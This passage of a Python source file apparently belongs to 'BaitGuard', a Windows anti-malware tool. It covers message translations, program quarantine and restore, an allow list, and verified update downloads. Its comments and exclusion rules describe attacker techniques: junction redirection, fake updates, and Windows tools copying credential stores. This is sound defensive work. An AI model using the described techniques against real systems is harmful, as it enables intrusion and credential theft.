    ("Aus Quarantaene wiederhergestellt: ", "Restored from quarantine: ", "Restaurado de la cuarentena: ",
     "Restauré depuis la quarantaine : ", "Ripristinato dalla quarantena: ", "Hersteld uit quarantaine: ",
     "Restaurado da quarentena: ", "Przywrócono z kwarantanny: ", "Karantinadan geri yüklendi: ", "Восстановлено из карантина: "),
    ("Aus Quarantaene geloescht: ", "Deleted from quarantine: ", "Eliminado de la cuarentena: ", "Supprimé de la quarantaine : ",
     "Eliminato dalla quarantena: ", "Verwijderd uit quarantaine: ", "Excluído da quarentena: ", "Usunięto z kwarantanny: ",
     "Karantinadan silindi: ", "Удалено из карантина: "),
    ("Quarantaene fehlgeschlagen: ", "Quarantine failed: ", "Error de cuarentena: ", "Échec de la quarantaine : ",
     "Quarantena non riuscita: ", "Quarantaine mislukt: ", "Falha na quarentena: ", "Kwarantanna nie powiodła się: ",
     "Karantina başarısız: ", "Ошибка карантина: "),
    ("Zielordner ist eine Verknuepfung - nicht wiederhergestellt", "target folder is a link - not restored",
     "la carpeta de destino es un enlace - no se restauró", "le dossier cible est un lien - non restauré",
     "la cartella di destinazione è un collegamento - non ripristinato", "doelmap is een koppeling - niet hersteld",
     "a pasta de destino é um link - não restaurado", "folder docelowy jest łączem - nie przywrócono",
     "hedef klasör bir bağlantı - geri yüklenmedi", "целевая папка - ссылка, не восстановлено"),
    ("Am Originalort liegt schon eine Datei", "a file already exists at the original location",
     "ya hay un archivo en la ubicación original", "un fichier existe déjà à l'emplacement d'origine",
     "esiste già un file nella posizione originale", "op de oorspronkelijke locatie staat al een bestand",
     "já existe um arquivo no local original", "w pierwotnym miejscu jest już plik", "orijinal konumda zaten bir dosya var",
     "в исходном месте уже есть файл"),
    ("nicht gefunden", "not found", "no encontrado", "introuvable", "non trovato", "niet gevonden", "não encontrado",
     "nie znaleziono", "bulunamadı", "не найдено"),
    ("Konnte {0} nicht entfernen: ", "Could not remove {0}: ", "No se pudo eliminar {0}: ", "Impossible de supprimer {0} : ",
     "Impossibile rimuovere {0}: ", "Kon {0} niet verwijderen: ", "Não foi possível remover {0}: ", "Nie można usunąć {0}: ",
     "{0} kaldırılamadı: ", "Не удалось удалить {0}: "),
    # ---- internet block, user actions, settings
    ("Internet-Sperre fuer {0} fehlgeschlagen", "Internet block for {0} failed", "Error al bloquear Internet para {0}",
     "Échec du blocage Internet pour {0}", "Blocco Internet per {0} non riuscito", "Internetblokkering voor {0} mislukt",
     "Falha ao bloquear a Internet para {0}", "Nie udało się zablokować internetu dla {0}", "{0} için internet engellenemedi",
     "Не удалось заблокировать интернет для {0}"),
    ("Explorer-Neustart fehlgeschlagen: ", "Explorer restart failed: ", "Error al reiniciar Explorer: ",
     "Échec du redémarrage d'Explorer : ", "Riavvio di Explorer non riuscito: ", "Verkenner opnieuw starten mislukt: ",
     "Falha ao reiniciar o Explorer: ", "Nie udało się ponownie uruchomić Eksploratora: ", "Explorer yeniden başlatılamadı: ",
     "Не удалось перезапустить Проводник: "),
    (" nach Immer-erlauben fortgesetzt, Internet-Sperre aufgehoben", " resumed after Always allow, internet block lifted",
     " reanudado tras Permitir siempre, bloqueo de internet levantado", " repris après Toujours autoriser, blocage internet levé",
     " ripreso dopo Consenti sempre, blocco internet rimosso", " hervat na Altijd toestaan, internetblokkade opgeheven",
     " retomado após Permitir sempre, bloqueio de internet removido", " wznowiony po Zawsze zezwalaj, blokada internetu zdjęta",
     " Her zaman izin ver sonrası devam etti, internet engeli kaldırıldı", " возобновлён после «Всегда разрешать», блокировка интернета снята"),
    (" vom Benutzer fortgesetzt, Internet-Sperre aufgehoben", " resumed by the user, internet block lifted",
     " reanudado por el usuario, bloqueo de Internet levantado", " repris par l'utilisateur, blocage Internet levé",
     " ripreso dall'utente, blocco Internet rimosso", " door de gebruiker hervat, internetblokkering opgeheven",
     " retomado pelo usuário, bloqueio da Internet removido", " wznowiony przez użytkownika, blokadę internetu zdjęto",
     " kullanıcı tarafından sürdürüldü, internet engeli kaldırıldı", " возобновлён пользователем, блокировка интернета снята"),
    (" vom Benutzer beendet", " killed by the user", " finalizado por el usuario", " arrêté par l'utilisateur",
     " terminato dall'utente", " door de gebruiker beëindigd", " encerrado pelo usuário", " zakończony przez użytkownika",
     " kullanıcı tarafından sonlandırıldı", " завершён пользователем"),
    ("Alle Internet-Sperren aufgehoben", "All internet blocks lifted", "Todos los bloqueos de Internet levantados",
     "Tous les blocages Internet levés", "Tutti i blocchi Internet rimossi", "Internetblokkeringen allemaal opgeheven",
     "Todos os bloqueios da Internet removidos", "Zdjęto wszystkie blokady internetu", "Tüm internet engelleri kaldırıldı",
     "Все блокировки интернета сняты"),
    ("Immer erlaubt (selbst hinzugefuegt): ", "Always allowed (added yourself): ", "Siempre permitido (añadido por ti): ",
     "Toujours autorisé (ajouté par vous) : ", "Sempre consentito (aggiunto da te): ", "Altijd toegestaan (zelf toegevoegd): ",
     "Sempre permitido (adicionado por você): ", "Zawsze dozwolone (dodane samodzielnie): ", "Her zaman izinli (kendin ekledin): ",
     "Всегда разрешено (добавлено вручную): "),
    ("Immer erlaubt: ", "Always allowed: ", "Siempre permitido: ", "Toujours autorisé : ", "Sempre consentito: ",
     "Altijd toegestaan: ", "Sempre permitido: ", "Zawsze dozwolone: ", "Her zaman izinli: ", "Всегда разрешено: "),
    ("Erlaubnis entfernt: ", "Permission removed: ", "Permiso eliminado: ", "Autorisation retirée : ", "Permesso rimosso: ",
     "Toestemming verwijderd: ", "Permissão removida: ", "Usunięto zezwolenie: ", "İzin kaldırıldı: ", "Разрешение удалено: "),
    ("Einstellungen gespeichert", "Settings saved", "Ajustes guardados", "Réglages enregistrés", "Impostazioni salvate",
     "Instellingen opgeslagen", "Configurações salvas", "Zapisano ustawienia", "Ayarlar kaydedildi", "Настройки сохранены"),
    ("Einstellungen nicht gespeichert: ", "Settings not saved: ", "Ajustes no guardados: ", "Réglages non enregistrés : ",
     "Impostazioni non salvate: ", "Instellingen niet opgeslagen: ", "Configurações não salvas: ", "Nie zapisano ustawień: ",
     "Ayarlar kaydedilmedi: ", "Настройки не сохранены: "),
    (" (abweichend: ", " (changed: ", " (modificados: ", " (modifiés : ", " (modificate: ", " (gewijzigd: ", " (alterados: ",
     " (zmienione: ", " (değiştirilenler: ", " (изменены: "),
    (" (Standard)", " (default)", " (predeterminado)", " (par défaut)", " (predefinite)", " (standaard)", " (padrão)",
     " (domyślne)", " (varsayılan)", " (по умолчанию)"),
    ("Sprache nicht gespeichert: ", "Language not saved: ", "Idioma no guardado: ", "Langue non enregistrée : ",
     "Lingua non salvata: ", "Taal niet opgeslagen: ", "Idioma não salvo: ", "Nie zapisano języka: ", "Dil kaydedilmedi: ",
     "Язык не сохранён: "),
    ("Sprache: ", "Language: ", "Idioma: ", "Langue : ", "Lingua: ", "Taal: ", "Idioma: ", "Język: ", "Dil: ", "Язык: "),
    ("Wochenbericht fehlgeschlagen: ", "Weekly summary failed: ", "Error en el resumen semanal: ",
     "Échec du résumé hebdomadaire : ", "Riepilogo settimanale non riuscito: ", "Weekoverzicht mislukt: ",
     "Falha no resumo semanal: ", "Raport tygodniowy nie powiódł się: ", "Haftalık özet başarısız: ",
     "Ошибка недельного отчёта: "),
    ("Benachrichtigung fehlgeschlagen: ", "Notification failed: ", "Error en la notificación: ", "Échec de la notification : ",
     "Notifica non riuscita: ", "Melding mislukt: ", "Falha na notificação: ", "Powiadomienie nie powiodło się: ",
     "Bildirim başarısız: ", "Ошибка уведомления: "),
    # ---- windows
    ("Taskleisten-Knopf nicht umgeschaltet: ", "Taskbar button not switched: ", "Botón de la barra de tareas no cambiado: ",
     "Bouton de la barre des tâches non basculé : ", "Pulsante della barra delle applicazioni non cambiato: ",
     "Taakbalkknop niet omgeschakeld: ", "Botão da barra de tarefas não alternado: ", "Nie przełączono przycisku paska zadań: ",
     "Görev çubuğu düğmesi değiştirilemedi: ", "Кнопка панели задач не переключена: "),
    ("Fenster nicht getarnt: ", "Window not cloaked: ", "Ventana no ocultada: ", "Fenêtre non masquée : ",
     "Finestra non nascosta: ", "Venster niet verborgen: ", "Janela não ocultada: ", "Nie ukryto okna: ",
     "Pencere gizlenemedi: ", "Окно не скрыто: "),
    ("Fenster nicht gezeigt: ", "Window not shown: ", "Ventana no mostrada: ", "Fenêtre non affichée : ",
     "Finestra non mostrata: ", "Venster niet getoond: ", "Janela não exibida: ", "Nie pokazano okna: ",
     "Pencere gösterilemedi: ", "Окно не показано: "),
    ("Fenster nicht nach hinten: ", "Window not moved to back: ", "Ventana no enviada al fondo: ", "Fenêtre non mise en arrière-plan : ",
     "Finestra non spostata dietro: ", "Venster niet naar achteren: ", "Janela não enviada para trás: ", "Nie przeniesiono okna do tyłu: ",
     "Pencere arkaya alınamadı: ", "Окно не перемещено назад: "),
    ("Fenster nicht enttarnt: ", "Window not uncloaked: ", "Ventana no desocultada: ", "Fenêtre non démasquée : ",
     "Finestra non resa visibile: ", "Venster niet zichtbaar gemaakt: ", "Janela não reexibida: ", "Nie odkryto okna: ",
     "Pencere görünür yapılamadı: ", "Окно не раскрыто: "),
    ("Fensterrahmen nicht angepasst: ", "Window frame not adjusted: ", "Marco de la ventana no ajustado: ",
     "Cadre de la fenêtre non ajusté : ", "Cornice della finestra non adattata: ", "Vensterrand niet aangepast: ",
     "Moldura da janela não ajustada: ", "Nie dopasowano ramki okna: ", "Pencere çerçevesi ayarlanamadı: ",
     "Рамка окна не настроена: "),
    ("WebView-Sichtbarkeit setzen fehlgeschlagen: ", "Setting WebView visibility failed: ",
     "Error al cambiar la visibilidad de WebView: ", "Échec du réglage de la visibilité WebView : ",
     "Impostazione della visibilità di WebView non riuscita: ", "WebView-zichtbaarheid instellen mislukt: ",
     "Falha ao definir a visibilidade do WebView: ", "Nie udało się ustawić widoczności WebView: ",
     "WebView görünürlüğü ayarlanamadı: ", "Не удалось задать видимость WebView: "),
    ("Aufwaermen des Fensters fehlgeschlagen: ", "Window warm-up failed: ", "Error al preparar la ventana: ",
     "Échec de la préparation de la fenêtre : ", "Preparazione della finestra non riuscita: ", "Venster voorbereiden mislukt: ",
     "Falha ao preparar a janela: ", "Przygotowanie okna nie powiodło się: ", "Pencere hazırlanamadı: ",
     "Не удалось подготовить окно: "),
    # ---- update
    ("Update-Datei nicht gefunden:", "Update file not found:", "Archivo de actualización no encontrado:",
     "Fichier de mise à jour introuvable :", "File di aggiornamento non trovato:", "Updatebestand niet gevonden:",
     "Arquivo de atualização não encontrado:", "Nie znaleziono pliku aktualizacji:", "Güncelleme dosyası bulunamadı:",
     "Файл обновления не найден:"),
    ("Checksum mismatch - update cancelled", "checksum mismatch - update cancelled",
     "la suma de comprobación no coincide - actualización cancelada", "somme de contrôle incorrecte - mise à jour annulée",
     "checksum non corrispondente - aggiornamento annullato", "controlesom komt niet overeen - update geannuleerd",
     "soma de verificação não confere - atualização cancelada", "niezgodna suma kontrolna - aktualizację przerwano",
     "sağlama toplamı uyuşmuyor - güncelleme iptal edildi", "контрольная сумма не совпадает - обновление отменено"),
    ("unsicherer Pfad im ZIP: ", "unsafe path in ZIP: ", "ruta insegura en el ZIP: ", "chemin non sûr dans le ZIP : ",
     "percorso non sicuro nello ZIP: ", "onveilig pad in ZIP: ", "caminho inseguro no ZIP: ", "niebezpieczna ścieżka w ZIP: ",
     "ZIP içinde güvensiz yol: ", "небезопасный путь в ZIP: "),
    ("BaitGuard.exe missing in the update", "BaitGuard.exe missing in update", "falta BaitGuard.exe en la actualización",
     "BaitGuard.exe absent de la mise à jour", "BaitGuard.exe mancante nell'aggiornamento", "BaitGuard.exe ontbreekt in de update",
     "BaitGuard.exe ausente na atualização", "brak BaitGuard.exe w aktualizacji", "güncellemede BaitGuard.exe eksik",
     "в обновлении нет BaitGuard.exe"),
    ("Update fehlgeschlagen - Details im Protokoll", "Update failed - details in the log",
     "Error en la actualización - detalles en el registro", "Échec de la mise à jour - détails dans le journal",
     "Aggiornamento non riuscito - dettagli nel registro", "Bijwerken mislukt - details in het logboek",
     "Falha na atualização - detalhes no log", "Aktualizacja nie powiodła się - szczegóły w dzienniku",
     "Güncelleme başarısız - ayrıntılar günlükte", "Не удалось обновить - подробности в журнале"),
    ("Update fehlgeschlagen: ", "Update failed: ", "Error en la actualización: ", "Échec de la mise à jour : ",
     "Aggiornamento non riuscito: ", "Bijwerken mislukt: ", "Falha na atualização: ", "Aktualizacja nie powiodła się: ",
     "Güncelleme başarısız: ", "Не удалось обновить: "),
    ("Update-Pruefung fehlgeschlagen: ", "Update check failed: ", "Error al buscar actualizaciones: ",
     "Échec de la recherche de mises à jour : ", "Controllo aggiornamenti non riuscito: ", "Controle op updates mislukt: ",
     "Falha ao procurar atualizações: ", "Sprawdzanie aktualizacji nie powiodło się: ", "Güncelleme denetimi başarısız: ",
     "Ошибка проверки обновлений: "),
    ("Update-Fenster laedt nicht - Update laeuft trotzdem weiter", "Update window does not load - update continues anyway",
     "La ventana de actualización no carga - la actualización continúa igualmente",
     "La fenêtre de mise à jour ne se charge pas - la mise à jour continue quand même",
     "La finestra di aggiornamento non si carica - l'aggiornamento continua comunque",
     "Updatevenster laadt niet - update gaat toch door",
     "A janela de atualização não carrega - a atualização continua mesmo assim",
     "Okno aktualizacji się nie ładuje - aktualizacja trwa mimo to",
     "Güncelleme penceresi yüklenmiyor - güncelleme yine de sürüyor",
     "Окно обновления не загружается - обновление всё равно продолжается"),
    ("Update-Fenster nicht nach vorn: ", "Update window not brought to front: ",
     "Ventana de actualización no traída al frente: ", "Fenêtre de mise à jour non mise au premier plan : ",
     "Finestra di aggiornamento non portata in primo piano: ", "Updatevenster niet naar voren gehaald: ",
     "Janela de atualização não trazida para a frente: ", "Nie przeniesiono okna aktualizacji na wierzch: ",
     "Güncelleme penceresi öne getirilemedi: ", "Окно обновления не выведено на передний план: "),
    ("Update-Fenster: ", "Update window: ", "Ventana de actualización: ", "Fenêtre de mise à jour : ",
     "Finestra di aggiornamento: ", "Updatevenster: ", "Janela de atualização: ", "Okno aktualizacji: ",
     "Güncelleme penceresi: ", "Окно обновления: "),
    ("Update gestartet (public) aus {0}", "Update started (download) from {0}", "Actualización iniciada (descarga) desde {0}",
     "Mise à jour lancée (téléchargement) depuis {0}", "Aggiornamento avviato (download) da {0}",
     "Update gestart (download) vanuit {0}", "Atualização iniciada (download) a partir de {0}",
     "Rozpoczęto aktualizację (pobrana) z {0}", "Güncelleme başlatıldı (indirilen), kaynak: {0}",
     "Обновление запущено (загруженное) из {0}"),
    ("Update gestartet (local) aus {0}", "Update started (local build) from {0}",
     "Actualización iniciada (compilación local) desde {0}", "Mise à jour lancée (version locale) depuis {0}",
     "Aggiornamento avviato (build locale) da {0}", "Update gestart (lokale build) vanuit {0}",
     "Atualização iniciada (build local) a partir de {0}", "Rozpoczęto aktualizację (lokalna kompilacja) z {0}",
     "Güncelleme başlatıldı (yerel derleme), kaynak: {0}", "Обновление запущено (локальная сборка) из {0}"),
    ("Update gestartet (lokales Skript, Windows fragt nach Admin-Rechten)",
     "Update started (local script, Windows asks for admin rights)",
     "Actualización iniciada (script local, Windows pide derechos de administrador)",
     "Mise à jour lancée (script local, Windows demande les droits administrateur)",
     "Aggiornamento avviato (script locale, Windows chiede i diritti di amministratore)",
     "Update gestart (lokaal script, Windows vraagt om beheerdersrechten)",
     "Atualização iniciada (script local, o Windows pede direitos de administrador)",
     "Rozpoczęto aktualizację (lokalny skrypt, Windows prosi o uprawnienia administratora)",
     "Güncelleme başlatıldı (yerel betik, Windows yönetici hakları istiyor)",
     "Обновление запущено (локальный сценарий, Windows запрашивает права администратора)"),
    ("Update auf {0} gestartet", "Update to {0} started", "Actualización a {0} iniciada", "Mise à jour vers {0} lancée",
     "Aggiornamento a {0} avviato", "Update naar {0} gestart", "Atualização para {0} iniciada",
     "Rozpoczęto aktualizację do {0}", "{0} sürümüne güncelleme başlatıldı", "Запущено обновление до {0}"),
    ("Update vom Nutzer gestoppt - alte Version wird wieder gestartet",
     "Update stopped by the user - old version is started again",
     "Actualización detenida por el usuario - se vuelve a iniciar la versión anterior",
     "Mise à jour arrêtée par l'utilisateur - l'ancienne version redémarre",
     "Aggiornamento interrotto dall'utente - viene riavviata la versione precedente",
     "Update door de gebruiker gestopt - oude versie wordt weer gestart",
     "Atualização interrompida pelo usuário - a versão antiga é iniciada novamente",
     "Aktualizacja zatrzymana przez użytkownika - stara wersja jest uruchamiana ponownie",
     "Güncelleme kullanıcı tarafından durduruldu - eski sürüm yeniden başlatılıyor",
     "Обновление остановлено пользователем - снова запускается старая версия"),
    ("Update abgebrochen: Windows-Abfrage abgelehnt oder Updater nicht gestartet",
     "Update cancelled: Windows prompt declined or updater not started",
     "Actualización cancelada: se rechazó el aviso de Windows o el actualizador no se inició",
     "Mise à jour annulée : invite Windows refusée ou programme de mise à jour non lancé",
     "Aggiornamento annullato: richiesta di Windows rifiutata o programma di aggiornamento non avviato",
     "Update geannuleerd: Windows-vraag geweigerd of updateprogramma niet gestart",
     "Atualização cancelada: aviso do Windows recusado ou atualizador não iniciado",
     "Aktualizacja przerwana: odrzucono monit Windows lub nie uruchomiono aktualizatora",
     "Güncelleme iptal edildi: Windows istemi reddedildi veya güncelleyici başlatılmadı",
     "Обновление отменено: запрос Windows отклонён или программа обновления не запущена"),
    ("Update: ", "Update: ", "Actualización: ", "Mise à jour : ", "Aggiornamento: ", "Update: ", "Atualização: ",
     "Aktualizacja: ", "Güncelleme: ", "Обновление: "),
    # last resort for "<function> fehlgeschlagen: <error>" lines (function names are technical identifiers)
    (" fehlgeschlagen: ", " failed: ", " falló: ", " a échoué : ", " non riuscito: ", " mislukt: ", " falhou: ",
     " nie powiodło się: ", " başarısız: ", " - ошибка: "),
]
EN += [(r[0], r[1]) for r in MORE_TEXT]
MORE_I18N = {lang: {r[0]: r[i + 1] for r in MORE_TEXT} for i, lang in enumerate(MORE_LANGS)}


_TR_TABLES = {}


def _tr_table(lang):
    """One regex over all German texts (longest first): a single pass, so a translation is never translated again.
    {0}, {1} in a text match variable parts. A word-like text matches only as a whole word and never as a path
    segment (C:\\...\\Autostart\\x.lnk stays). Grouped by first character: the regex engine then skips all other
    positions quickly (events.log can have many thousand lines)."""
    if lang not in _TR_TABLES:
        own = {**dict(EN), **EVENT_TEXT.get(lang, {}), **ACCESS_I18N.get(lang, {}), **MORE_I18N.get(lang, {})}
        keys = sorted(own, key=lambda k: -len(re.sub(r"\{\d\}", "", k)))
        groups = {}
        for i, k in enumerate(keys):
            parts = re.split(r"\{(\d)\}", k[1:])
            rx = "".join(re.escape(p) if j % 2 == 0 else
                         (f"(?P<k{i}_{p}>[^\\n]*)" if j == len(parts) - 2 and not parts[-1] else f"(?P<k{i}_{p}>[^\\n]*?)")
                         for j, p in enumerate(parts))
            first = re.escape(k[0])
            if k[0].isalpha():
                rx = f"(?<!(?:[^\\W\\d_]|\\\\){first})" + rx
            if k[-1].isalpha():
                rx += r"(?![^\W\d_]|\\)"
            groups.setdefault(first, []).append(f"(?P<k{i}>{rx})")
        _TR_TABLES[lang] = (re.compile("|".join(f"{c}(?:{'|'.join(a)})" for c, a in groups.items())), keys, own)
    return _TR_TABLES[lang]


def translate(text, lang):
    """Output a German event text in lang. Variable parts ({0}) are translated too (they may hold more event text)."""
    if lang == "de" or not text:
        return text
    rx, keys, own = _tr_table(lang)

    def sub(m):
        i = int(m.lastgroup[1:])
        return re.sub(r"\{(\d)\}", lambda p: translate(m.group(f"k{i}_{p.group(1)}"), lang), own[keys[i]])
    return rx.sub(sub, text)


def to_en(text):
    """Translate known German event texts; unknown ones stay German."""
    return translate(text, "en")


def file_sha256(path):
    st = os.stat(path)
    key = (os.path.normcase(path), st.st_size, st.st_mtime_ns)
    if key not in _HASHES:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
        if len(_HASHES) > 500:
            _HASHES.clear()
        _HASHES[key] = h.hexdigest()
    return _HASHES[key]


def is_allowed(path, allowed=None):
    """Always allowed by the user? Applies only to exactly this file: replaced/updated -> warning again."""
    allowed = load_json(ALLOWED, []) if allowed is None else allowed
    if not path or not isinstance(allowed, list):
        return False
    norm = os.path.normcase(path)
    hashes = {a.get("sha256") for a in allowed if isinstance(a, dict) and os.path.normcase(str(a.get("path", ""))) == norm}
    if not hashes:
        return False
    try:
        return file_sha256(path) in hashes
    except OSError:
        return False


def can_allow(path):
    """May the user allow this program for good? Never script hosts (python/node/powershell run any code),
    never Windows' own programs (esentutl & co. copy stores) and never BaitGuard itself."""
    win = os.path.normcase(os.environ.get("SystemRoot", "C:\\Windows")) + os.sep
    return (bool(path) and path.lower().endswith(".exe") and os.path.isfile(path) and not script_host(path)
            and not os.path.normcase(path).startswith(win) and os.path.normcase(path) != os.path.normcase(OWN_EXE))


def allow_program(path):
    allowed = [a for a in load_json(ALLOWED, []) if isinstance(a, dict)
               and os.path.normcase(str(a.get("path", ""))) != os.path.normcase(path)]
    allowed.append({"path": path, "sha256": file_sha256(path)})
    save_json(ALLOWED, allowed)


def unallow_program(path):
    save_json(ALLOWED, [a for a in load_json(ALLOWED, []) if isinstance(a, dict) and a.get("path") != path])


def quarantine_ok(path, copy=False):
    """Only programs from user folders: never Windows, Program Files or script programs (your Python!).
    copy=True: a proven store copy (same SHA-256) may be named node.exe or python.exe (G58-2)."""
    p = (path or "").lower()
    return (bool(p) and os.path.isfile(path) and not in_system_dir(p) and not p.startswith(ADMIN_PREFIXES)
            and (copy or os.path.basename(p) not in SCRIPT_HOSTS) and p != OWN_EXE)


@contextlib.contextmanager
def pinned(path, is_dir=False):
    """Opens file/folder and keeps the handle open: meanwhile nobody can rename a parent folder or
    swap it for a junction (Windows refuses). Returns the real location (junctions resolved) for checking.
    Without this, malware could redirect the folder between check and move and make BaitGuard (admin) e.g.
    move its own BaitGuard.exe in Program Files "into quarantine"."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateFileW.restype = ctypes.c_void_p
    k32.CreateFileW.argtypes = [ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p,
                                ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p]
    k32.GetFinalPathNameByHandleW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong]
    k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # read attributes + SYNCHRONIZE; all share modes (also delete: our own move); do not follow reparse point
    h = k32.CreateFileW(path, 0x80 | 0x00100000, 7, None, 3, 0x00200000 | (0x02000000 if is_dir else 0), None)
    if h is None or h == ctypes.c_void_p(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        buf = ctypes.create_unicode_buffer(32768)
        n = k32.GetFinalPathNameByHandleW(h, buf, 32768, 0)
        real = buf.value[:n] if 0 < n < 32768 else ""
        if real.startswith("\\\\?\\UNC\\"):
            real = "\\\\" + real[8:]
        elif real.startswith("\\\\?\\"):
            real = real[4:]
        yield real
    finally:
        k32.CloseHandle(h)


def same_path(a, b):
    return bool(a) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))


def quarantine_file(path, copy=False):
    """Move a killed program into the locked folder. Returns: new path or None."""
    if not SETTINGS["quarantine"] or not quarantine_ok(path, copy):
        return None
    os.makedirs(QUARANTINE_DIR, exist_ok=True)
    for _ in range(10):  # the killed process releases the file only after a moment
        try:
            with pinned(path) as real:
                if not same_path(real, path) or is_reparse(real) or not quarantine_ok(real, copy):
                    log(f"Quarantaene abgelehnt: {path} liegt in Wirklichkeit unter {real} (Junction?)")
                    return None
                digest = file_sha256(real)
                dest = os.path.join(QUARANTINE_DIR, digest + ".quarantine")
                shutil.move(real, dest)
            subprocess.run([sysexe("icacls.exe"), dest, "/reset", "/Q"], capture_output=True, timeout=30,
                           creationflags=subprocess.CREATE_NO_WINDOW)  # inherit admin-only from the folder
            break
        except OSError:
            time.sleep(0.5)
    else:
        return None
    items = [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != digest]
    items.append({"id": digest, "path": path, "time": datetime.datetime.now().isoformat(timespec="seconds")})
    save_json(QUARANTINE, items)
    log(f"In Quarantaene: {path}")
    return dest


def _quarantine_item(qid):
    if not isinstance(qid, str) or not re.fullmatch(r"[0-9a-f]{64}", qid):
        return None
    return next((q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") == qid), None)


def restore_file(qid):
    item = _quarantine_item(qid)
    if not item:
        return "nicht gefunden"
    dst = item["path"]
    d = os.path.dirname(dst)
    while d and os.path.dirname(d) != d:  # a junction could redirect the write-back to C:\Windows
        if is_reparse(d):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        d = os.path.dirname(d)
    if os.path.exists(dst):
        return "Am Originalort liegt schon eine Datei"
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    with pinned(os.path.dirname(dst), True) as real:  # pin the target folder: no redirect between check and write
        if not same_path(real, os.path.dirname(dst)):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        if os.path.exists(dst):
            return "Am Originalort liegt schon eine Datei"
        shutil.move(os.path.join(QUARANTINE_DIR, qid + ".quarantine"), dst)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene wiederhergestellt: {dst}")
    return ""


def delete_quarantined(qid):
    if not _quarantine_item(qid):
        return "nicht gefunden"
    f = os.path.join(QUARANTINE_DIR, qid + ".quarantine")
    if os.path.exists(f):
        os.remove(f)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene geloescht: {qid}")
    return ""


def machine_roots():
    """DER root certificates of the machine store only (only admins change it). Python's default context also
    trusts roots in the user's own store, which any program of the user can add."""
    c = ctypes.WinDLL("crypt32", use_last_error=True)
    c.CertOpenStore.restype = c.CertEnumCertificatesInStore.restype = ctypes.c_void_p
    c.CertOpenStore.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_void_p, ctypes.c_uint, ctypes.c_wchar_p]
    c.CertEnumCertificatesInStore.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    c.CertCloseStore.argtypes = [ctypes.c_void_p, ctypes.c_uint]

    class CTX(ctypes.Structure):
        _fields_ = [("enc", ctypes.c_uint), ("data", ctypes.POINTER(ctypes.c_ubyte)), ("size", ctypes.c_uint)]

    out = []
    for name in ("ROOT", "AuthRoot"):  # AuthRoot: roots Windows downloads on demand
        store = c.CertOpenStore(10, 0, None, 0x20000 | 0x8000, name)  # SYSTEM_W, LOCAL_MACHINE | READONLY
        if not store:
            continue
        cur = None
        while True:
            cur = c.CertEnumCertificatesInStore(store, cur)
            if not cur:
                break
            ctx = ctypes.cast(cur, ctypes.POINTER(CTX)).contents
            out.append(ctypes.string_at(ctx.data, ctx.size))
        c.CertCloseStore(store, 0)
    return out


def https_opener():
    """Update downloads: no proxy (user setting) and only machine root certificates - a proxy or root
    certificate set up without admin rights cannot fake an update that then runs as admin."""
    import ssl, urllib.request
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    for der in machine_roots():
        try:
            ctx.load_verify_locations(cadata=der)
        except ssl.SSLError:
            pass  # a broken certificate in the store must not stop the update
    return urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx))


def latest_release():
    """(tag, ZIP URL, SHA256 URL) of the newest GitHub release."""
    import urllib.request
    req = urllib.request.Request(f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest",
                                 headers={"User-Agent": "BaitGuard", "Accept": "application/vnd.github+json"})
    with https_opener().open(req, timeout=15) as r:
        data = json.load(r)
    prefix = f"https://github.com/{GITHUB_REPO}/releases/download/"
    urls = {a.get("name", ""): a.get("browser_download_url", "") for a in data.get("assets", [])}
    zip_name = next((n for n in urls if n.endswith("-windows.zip") and urls[n].startswith(prefix)), None)
    sha = urls.get(f"{zip_name}.sha256", "") if zip_name else ""
    return data.get("tag_name", ""), urls.get(zip_name), sha if sha.startswith(prefix) else None


def install_update(zip_url, sha_url):
    """Download ZIP, compare checksum, extract, helper script replaces Program Files and restarts."""
    import urllib.request, zipfile
    work = os.path.join(APP_DIR, "update")
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)
    z = os.path.join(work, "new.zip")
    web = https_opener()
    with web.open(zip_url, timeout=30) as r, open(z, "wb") as f:
        shutil.copyfileobj(r, f)
    with web.open(sha_url, timeout=15) as r:
        want = r.read().decode().split()[0].lower()
    if file_sha256(z) != want:
        raise ValueError("Checksum mismatch - update cancelled")
    with zipfile.ZipFile(z) as f:
        for name in f.namelist():  # no paths outside the update folder (../)
            if name.startswith(("/", "\\")) or ".." in name.replace("\\", "/").split("/"):
                raise ValueError(f"unsicherer Pfad im ZIP: {name}")
        f.extractall(work)
    new = os.path.join(work, "BaitGuard")
    if not os.path.isfile(os.path.join(new, "BaitGuard.exe")):
        raise ValueError("BaitGuard.exe missing in the update")
    # The new version replaces itself (own window, no CMD). It runs from the admin-protected
    # update folder and inherits admin rights; run_updater() checks the folder once more.
    exe = os.path.join(new, "BaitGuard.exe")
    flags = subprocess.CREATE_NEW_PROCESS_GROUP
    try:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags | 0x01000000)  # BREAKAWAY_FROM_JOB
    except OSError:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags)


def parse_settings(data):
    """Checked settings as a new dict. Unknown keys or wrong values: keep the default."""
    out = dict(DEFAULT_SETTINGS)
    if isinstance(data, dict):
